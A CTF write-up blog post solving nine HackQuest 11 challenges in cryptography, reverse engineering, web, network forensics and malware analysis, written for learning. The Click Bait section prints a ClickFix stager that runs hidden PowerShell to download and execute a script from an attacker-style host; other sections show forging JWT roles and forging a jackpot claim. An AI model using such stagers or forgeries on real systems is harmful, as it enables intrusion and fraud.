# HackQuest 11 – Round 1 CTF Writeups
 
**Author:** Divyanshu Mehra

TCS HackQuest is a national-level Capture the Flag (CTF) competition run by Tata Consultancy Services for final-year students in India. Round 1 is an online contest of about six hours. Each person plays alone, solving challenges in web security, cryptography, forensics, network analysis and reverse engineering. Top performers go through further rounds, including a final round at TCS, and can win prizes and chances for interviews with TCS's cybersecurity team. This post covers my Round 1 writeups from Season 11.
 
I solved 9 challenges in Round 1 of HackQuest 11. This post has a short writeup for each one, covering what I saw, what I did and what I learned.
 
**Challenges covered**
 
1. Ink Does Not Lie
2. Cipher Spice
3. Spin Your Luck
4. Murphy's Echoes
5. The Forgotten Agent
6. Identity Leak
7. Secret Kickoff
8. Blank Signature
9. Click Bait
 
---
 
## 1. Ink Does Not Lie
 
**Challenge details**
 
- **Name:** Ink Does Not Lie
- **Category:** Cryptography / Forensics
 
**Objective**
 
Find the one real vault secret in a cache export where some of the data was encrypted and some of it was fake.
 
**Initial analysis**
 
- The archive had one file, `cache_export_cACFcbE5Cf.txt`, with 47 KEY/VALUE records.
- Most records were `session:xxxxxxxx` and their values looked like `seal:v1:<base64>`.
- Two records were keyring entries: `keyring:seal` and `keyring:jwt-hs256`.
- `keyring:seal` was in plain text. It said the cipher is XOR and it leaked the start of the key: `7a 4a 1d`.
- `keyring:jwt-hs256` was encrypted too.
 
**Solution steps**
 
1. Base64-decoded one session value and XORed its first bytes (`1f 33 57`) with the key start. The result was `65 79 4a`, which is `eyJ`. Every JWT starts with `eyJ`, so each session value was a JWT.
2. Every HS256 JWT starts with the same header: `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.` I used it as known text and XORed it with the encrypted data to get the key stream.
3. The key stream repeats after 22 bytes, so the full key is:
```
7a4a1d0620a3d67a7bf1b591f629b9736a1162da09f7
```
4. Decrypted all records with this repeating key.
   - The 45 session records became valid JWTs.
   - `keyring:jwt-hs256` became a JWK (`kty: oct`, `alg: HS256`). Its base64url `k` field is the real key used to sign the tokens.
5. Read the JWT payloads and filtered the ones with `sub = svc-vault`. There are five vault sessions: `56e428e7`, `41235f61`, `4791583b`, `da42d52a`, `2c819fb4`. Each one has a `secret` claim.
6. Calculated `HMAC-SHA256(header.payload)` with the JWK key and compared it with each token's signature using `hmac.compare_digest`. 41 tokens matched and 4 did not.
7. The four fake tokens were vault sessions whose secrets start with `HQ!!{...}`. Only `session:da42d52a` had a correct signature, and its secret has the real prefix.
 
**Key findings**
 
- A short repeating XOR key can be broken if you know even a small part of the plain text. Here the JWT header gave me that.
- Decrypting data does not prove it is real. The HMAC signature check is what showed which token was genuine.
 
**Flag**
 
```
HQ11{a6059966b3c24b88b450affd69f8e4ba}
```
 
**Conclusion**
 
XOR with a short repeating key is weak, and a successful decryption is not proof of authenticity. Always verify the signature before trusting the data.
 
---
 
## 2. Cipher Spice
 
**Challenge details**
 
- **Name:** Cipher Spice
- **Category:** Reverse Engineering
 
**Objective**
 
Find the 38-character flag that a small flag-checker program accepts.
 
**Initial analysis**
 
- The archive had `cipherspice_7db42FFa7a`, a 64-bit x86-64 ELF file (PIE, not stripped).
- The symbols `main`, `spice_cipher`, `rotate_left` and `TARGET_BYTES` were visible.
- `strings` showed that the program asks `Enter the flag:` and prints a different message for no input, a wrong flag or a correct flag. So it is a flag checker.
 
**Solution steps**
 
1. Disassembled `main` with:
```bash
objdump -d -M intel cipherspice_7db42FFa7a
```
   It reads one line, removes the trailing CR and needs the length to be `0x26` (38). Then for each character it runs `spice_cipher(c)`, XORs the result with `TARGET_BYTES[i]` and ORs all results together. The flag is correct only if the final value is 0.
2. Disassembled `spice_cipher`. It XORs the byte with `0xED` and then calls `rotate_left(x, 2)`, which rotates the 8 bits left by 2:
```
target = rotl8(plain ^ 0xED, 2)
```
3. Dumped `.rodata`. `TARGET_BYTES` is at offset `0x2020` (38 bytes, starting `96 f2 73 73 5a 6b 3e 7f ...`).
4. Reversed the steps for each byte with a small Python script:
```
plain = rotr8(target, 2) ^ 0xED
```
5. Checked the result with the program:
```bash
echo '<flag>' | ./cipherspice_7db42FFa7a
```
   It printed `[+] Correct flag. Submit it to the CTF platform.`
 
**Key findings**
 
- The program checks the flag one byte at a time using a fixed transformation (XOR, then rotate) against a stored table.
- Both steps can be undone, so the table can be turned straight back into the flag. No guessing is needed.
 
**Flag**
 
```
HQ11{7b2ad9e2d82ddfbe94148fa9a786776f}
```
 
**Conclusion**
 
When a checker compares your input with stored bytes after a simple reversible transformation, you can reverse the transformation and read the answer out of the binary.
 
---
 
## 3. Spin Your Luck
 
**Challenge details**
 
- **Name:** Spin Your Luck
- **Category:** Web
 
**Objective**
 
Get the Grand Jackpot on a spinning-wheel game that is built so you almost never win it.
 
**Initial analysis**
 
- In the Network tab, the page first calls `POST /api/spins` to get a `spinId`. After the wheel animation it calls `POST /api/claim-jackpot` with `{ spinId, segmentId: segment.id }`.
- In `wheel.js`, the list of possible results is filtered on the client side:
```js
pool = config.jackpotEnabled ? segments.slice() : segments.filter(seg => !seg.isJackpot)
```
  `jackpotEnabled` is false at the start, so the Grand Jackpot can never come in a normal spin.
- `WHEEL_CONFIG` is available on `window`, so it can be changed from the DevTools console.
 
**Solution steps**
 
1. In the Console I ran `WHEEL_CONFIG.jackpotEnabled = true` and spun the wheel many times. The jackpot was possible now, but the game also has fixed "near miss" results (`buildNearMissOutcome`) that stop one part before the jackpot about half the time. The real chance was only around 1 in 35 per spin, so I did not want to depend on luck.
2. I called the same two endpoints the game uses, directly from the console. First `POST /api/spins` to get a real `spinId`.
3. Then I found the Grand Jackpot part in `WHEEL_SEGMENTS` (the one where `isJackpot` is true) and sent:
```
POST /api/claim-jackpot
{ spinId, segmentId: jackpot.id }
```
4. The server replied with `success: true`, `title: "GRAND JACKPOT UNLOCKED"`, `segmentId: "GRAND_JACKPOT"` and the flag.
 
**Key findings**
 
- The server believes the `segmentId` sent by the client and never checks it against the result of the spin.
- `/api/spins` only gives a token. It does not save where the wheel really stopped. So any `segmentId`, even the jackpot, can be sent with a new `spinId`.
 
**Flag**
 
```
HQ11{e655c7247d9e801e3a7a8bc5850e2120}
```
 
**Conclusion**
 
Never trust the client for game results or prices. The server must decide and store the outcome itself, and then check the claim against it.
 
---
 
## 4. Murphy's Echoes
 
**Challenge details**
 
- **Name:** Murphy's Echoes
- **Category:** Network Forensics
 
**Objective**
 
Find a flag that was sneaked out of a network inside a packet capture.
 
**Initial analysis**
 
- The archive had `Murphys_Echoes_AD28c2Cb3A.pcap` (559 packets, Ethernet/IPv4). `tshark` and `scapy` were not available, so I read the pcap directly in Python, using the global header and the per-packet headers.
- Traffic summary:
  - 241 DNS TXT queries to `10.8.0.53` for random subdomains. This is a fake "flood" meant to distract.
  - About 75 ICMP echo (ping) packets between `10.8.0.7` and `10.8.0.1`.
  - Two UDP/5001 status report packets.
- The status reports said `outbound payload inspection: ON`, `dns inspection: ON` and `header inspection: OFF`, and that fragmentation is normal on this link. This hinted that the data was hidden in the IP header fields, not in the payload.
 
**Solution steps**
 
1. Every ICMP echo request and reply had the same payload, `TESSERACT-RELAY-7 LINK KEEPALIVE`. So the data field was not used.
2. Packets 393–555 (65 echo requests) were different. Their IP ID was in the range `0x4C00`–`0x4E0C`, and their flags/fragment-offset field was always like `0x20xx` (More-Fragments set and the low byte in the printable ASCII range).
3. The 65 packets came in a mixed order, so I sorted them by IP ID to get the real sending order.
4. Took the low byte of the fragment-offset field of each packet as one character.
5. Split the string using the high byte of the IP ID. This gave three groups:
   - two noise groups of 13–14 characters (high bytes `0x4C` and `0x4E`)
   - one clean 38-character message (high byte `0x4D`), which is the flag
 
**Key findings**
 
- The firewall only checked the payload and the DNS traffic. It never checked header fields (IP ID order and the fragment-offset byte).
- So the flag could leave the network hidden inside normal-looking ICMP keepalive pings.
 
**Flag**
 
```
HQ11{a1e4d27be44347b92d44ed9904591403}
```
 
**Conclusion**
 
Data can hide in packet header fields, not just in the payload. Security tools should also inspect headers, and a large amount of noisy traffic can be used to hide the real signal.
 
---
 
## 5. The Forgotten Agent
 
**Challenge details**
 
- **Name:** The Forgotten Agent
- **Category:** Digital Forensics / Incident Response (DFIR)
 
**Objective**
 
Use the evidence bundle to build the flag in the format `initial_pid:agent_id:trust_boundary:secret_value`.
 
**Initial analysis**
 
- The archive was a zip inside a zip. Inside was a DFIR evidence bundle with the folders `01_endpoint`, `02_network`, `03_ai_platform`, `04_threat_model` and `05_identity`, and a README that gives the flag format.
- So I needed four things: the first process ID, the agent ID, the trust boundary that was crossed and the secret value that was taken.
 
**Solution steps**
 
1. **Initial PID.** In `01_endpoint`, `browser_history.json` showed many visits to a fake blog, `devtechblog.io/tutorials/llm-deployment-checklist?verify=1`. `browser_downloads.json` showed that `msupdate_check.msi` was downloaded from `https://update.msync.pw/msupdate_check.msi` and then opened.
2. `process_events.jsonl` showed the real first process: an unsigned `powershell.exe` with a hidden window (**PID 41900**), started directly by `chrome.exe` and running a base64 `-EncodedCommand`. After decoding it, I saw it uses `WebClient` to download the same msi into `%APPDATA%\Microsoft\Windows\` and run it.
3. That process started `msupdate_check.exe` (PID 9103), which then connected to the outside using `certutil.exe`. This is a common dropper chain that abuses built-in Windows tools (LOLBin).
4. **Stolen token.** `recovered_dotenv_maya.txt` on the infected machine had a fixed `LEGACY_GW_TOKEN` with no MFA for the old v1 AI gateway. It was kept for AG-03 compatibility, according to a migration ticket it refers to.
5. `token_audit.jsonl` showed this same token being used from `185.220.101.47` (a Tor exit node range) and marked as `anomaly: external_source_ip`. `gateway_access.log` linked the same IP to `run-7f2a` calling `/api/v1/agents/AG-03/run` on the old gateway.
6. **Agent ID and trust boundary.** AG-03 (`retrieval-assistant-v1`) has no deployment manifest among the four in `03_ai_platform/deployment_manifests/`, so it is the agent nobody remembers deploying. It uses the `svc-tool-worker-shared` identity, and the trust boundary legend in `04_threat_model` gives that identity access to **TB-2** (restricted secrets-service).
7. `tool_call_records.jsonl` has the injected attack events (`tc-0attack01/02`, `run-7f2a`). They show AG-03 crossing TB-2 to get `secret/prod/infra/model-signing-key` (marked CRITICAL) and `secret/prod/deploy/registry-push-creds`.
8. **Secret value.** `vault_audit.log` recorded the actual value returned for the signing-key fetch: `MSK-2024-PROD-8d3c096d`.
 
**Key findings**
 
- The attack started with a fake blog and a fake update file, which led to a hidden PowerShell.
- The attacker found an old token that was never removed and used it against an old gateway.
- An old agent with no owner and no manifest shared an identity that could reach the secrets service. Nobody was watching it, so the attacker used it to steal a model-signing key.
 
**Flag**
 
```
HQ11{41900:AG-03:TB-2:MSK-2024-PROD-8d3c096d}
```
 
**Conclusion**
 
Old tokens, old gateways and agents that nobody owns are real risks. Remove what you no longer use, avoid shared identities, and give every agent a manifest and an owner.
 
---
 
## 6. Identity Leak
 
**Challenge details**
 
- **Name:** Identity Leak
- **Category:** Forensics / Cryptography
 
**Objective**
 
Find the hidden flag in a certificate and key pair.
 
**Initial analysis**
 
- The outer archive had another archive inside it, `identity_leak_b2c9f20BA9.zip`, with two files: `cert_b2c9f20BA9.pem` and `key_b2c9f20BA9.pem`.
- I ran `openssl x509 -text` on the certificate. It is a self-signed P-256 certificate for `auth.hackquest.local`. Nothing looked strange in the subject, issuer or validity dates.
 
**Solution steps**
 
1. Looked at the X509v3 extensions more closely. There was a **Netscape Comment** field with a base64 string:
```
SFExMXs1MTlmMmRhZjc4MjFiMWU3N2FmYzMwMzFlZGY3YTlkM30=
```
2. Decoded it:
```bash
openssl x509 -in cert_b2c9f20BA9.pem -text -noout | grep -A1 "Netscape Comment"
echo SFExMXs1MTlmMmRhZjc4MjFiMWU3N2FmYzMwMzFlZGY3YTlkM30= | base64 -d
```
 
**Key findings**
 
- The flag was stored in a metadata field of the certificate that nobody normally reads.
- The private key file was only there to distract and was not needed.
 
**Flag**
 
```
HQ11{519f2daf7821b1e77afc3031edf7a9d3}
```
 
**Conclusion**
 
A file that everyone trusts, like a certificate, can carry hidden data in its extra fields. Always read all the fields, not only the main ones.
 
---
 
## 7. Secret Kickoff
 
**Challenge details**
 
- **Name:** Secret Kickoff
- **Category:** Cryptography
 
**Objective**
 
Decode a secret meeting place hidden in a mailbox.
 
**Initial analysis**
 
- The archive had `secret-kickoff.mbox`, a mailbox export of three emails between `aarav@football.local` and `vivaan@football.local`.
- The last mail from Aarav had three rows of eight decimal numbers (from 0.000 to 1.000) and a `+F` at the end.
 
**Solution steps**
 
1. Each decimal is a fraction `n/26`, which gives a letter position starting from 1. For example `1.000 = 26/26 = Z` and `0.808 = 21/26 = U`. Converting all 24 values gave three 8-letter blocks:
```
ZUCHNSYF / FIQNLIJC / WUFWFCZZ
```
2. The `+F` at the end is the real key. F is the 6th letter, so a Caesar shift of +6 was applied on top of the number encoding.
3. Shifted every letter forward by 6 to remove the Caesar layer:
```
ZUCHNSYF -> FAINTYEL
FIQNLIJC -> LOWTROPI
WUFWFCZZ -> CALCLIFF
```
4. Joined the letters and split them into words: **FAINT YELLOW TROPICAL CLIFF**. I submitted this on the challenge page and got the flag.
 
**Key findings**
 
- The message had two simple layers: numbers turned into letters, then a Caesar shift.
- The small `+F` sign-off looked like a normal email ending but was the key.
 
**Flag**
 
```
HQ11{d0f5293a0fef766abaf754bf65c72643}
```
 
**Conclusion**
 
Look at small details like sign-offs, and peel the layers one at a time. Simple ciphers stacked together can look hard but are easy once you spot each layer.
 
---
 
## 8. Blank Signature
 
**Challenge details**
 
- **Name:** Blank Signature
- **Category:** Web
 
**Objective**
 
Log in as an admin when you only have a normal user account.
 
**Initial analysis**
 
- After logging in as a normal user, the Network tab showed that the session was stored in a `token` cookie, which is an HS256-signed JWT. The page's own hint, "check the biscuits", also pointed to cookies.
- I decoded the JWT on jwt.io:
```
header:  {"alg":"HS256","typ":"JWT"}
payload: {"username":"cyberpunk","role":"user","iat":...,"exp":...}
```
  The `role` field is what the backend uses to decide the user's privilege.
 
**Solution steps**
 
1. First I tried an `alg:none` fake token (blank signature) to skip verification, because the challenge name is "Blank Signature". The server rejected it and kept showing the normal user page.
2. Then I used the JWT Encoder on jwt.io, pasted the same header and payload with `role` changed to `"admin"`, and let it sign the token again as HS256.
3. Replaced the value of the `token` cookie with the new admin JWT and reloaded `/private`.
4. The server accepted the token and showed `Hello, longz! You are logged in as ADMIN` along with the flag.
 
**Key findings**
 
- The server accepted a token that was re-signed with a key that was not its real secret. So it never checks the JWT signature before trusting the claims.
- Because of this, anyone can change their own role and become admin.
 
**Flag**
 
```
HQ11{8051e66c0f6f6bc05fa621079e2ff21e}
```
 
**Conclusion**
 
A JWT is only safe if the server verifies the signature with its own secret on every request. Never trust the claims inside a token without that check.
 
---
 
## 9. Click Bait
 
**Challenge details**
 
- **Name:** Click Bait
- **Category:** Malware Analysis / Reverse Engineering
 
**Objective**
 
Work out what a fake "Verify you are human" page was really trying to run on the victim's computer.
 
**Initial analysis**
 
- The inner archive `click_bait_dCd686fBaf.zip` had `index.html`, `style.css`, `Verification_Tool.ps1` and `note.txt`. I only opened all four files as text and did not run anything.
- `note.txt` is an analyst log about a **ClickFix** attack. The victim sees a fake "Verify you are human" page and is told to press Win+R, Ctrl+V, then Enter. The note says the last execution step was removed to keep the challenge safe. The task is to find how the payload makes its key, decrypt the blob and find out what the attacker really wanted to run.
 
**Solution steps**
 
1. **`index.html` (fake captcha).** When the checkbox is ticked, JavaScript silently copies a stager to the clipboard:
```
powershell -w hidden -Command "iex (Invoke-RestMethod -Uri 'http://update-browser-cdn.xyz/Verification_Tool.ps1')"
```
2. **The three keystrokes.** Win+R opens the Run box, Ctrl+V pastes the stager, and Enter starts a hidden PowerShell that downloads `Verification_Tool.ps1` and runs it with `IEX`. The victim runs the attacker's command by herself, so no security control is bypassed.
3. **`Verification_Tool.ps1`.** The "Installing Root Certificates..." progress bar is only for show. `$encData` holds a big base64 blob. The function `b7_x` decodes it from base64 and XORs every byte with a repeating key, and the result is run with `IEX`. The key is `$p7 + $p8`:
   - `$p7` comes from decoding `$s6f = "NmY5Nw=="`, which is `6f97`.
   - `$p8` is taken from the C2's `style.css`, from a comment like `x-content-hash: <base64>`, and then base64-decoded.
4. **The missing half of the key.** The C2 is gone, but the same `style.css` is inside the archive. Its first line is `/* x-content-hash: Y2VhYg== */`, which decodes to `ceab`. The full key is:
```
6f97 + ceab = 6f97ceab   (8 bytes, repeating)
```
5. **Static decryption.** In Python, I base64-decoded `$encData` and XORed it with the repeating key `6f97ceab`, without running any PowerShell and never reaching the `IEX` step.
6. The output is the script the attacker wanted to run:
```powershell
Write-Progress -Activity "System Verification" -Status "100% Complete" -PercentComplete 100
Start-Sleep -Seconds 2
# Verification complete. Your flag: <flag>
```
 
**Key findings**
 
- ClickFix attacks do not break any security control. They trick the user into running the attacker's command.
- The payload was hidden with a repeating XOR key that was split in two parts, one inside the script and one on the attacker's server. The copy of `style.css` in the archive gave me the second half.
- The decrypted payload here was only a harmless fake "100% complete" screen. In a real attack this place would hold the real malware.
 
**Flag**
 
```
HQ11{cf6429be1b48d744e19117a65c821456}
```
 
**Conclusion**
 
Never paste and run commands from a web page, even if it says it is for verification. When analysing a sample, read and decode it statically instead of running it.
 
---
 
## Final Thoughts
 
Across these 9 challenges, a few ideas kept coming back:
 
- Weak encryption (short repeating XOR) falls quickly once you know a small part of the plain text.
- Never trust data from the client, whether it is a game result or a JWT. The server must verify everything.
- Attackers hide data in places people forget to check: packet headers, certificate fields and old unused tokens.
- Read everything carefully, take small details seriously, and solve one layer at a time.
 
Thanks for reading!
 
*— Divyanshu Mehra*
 
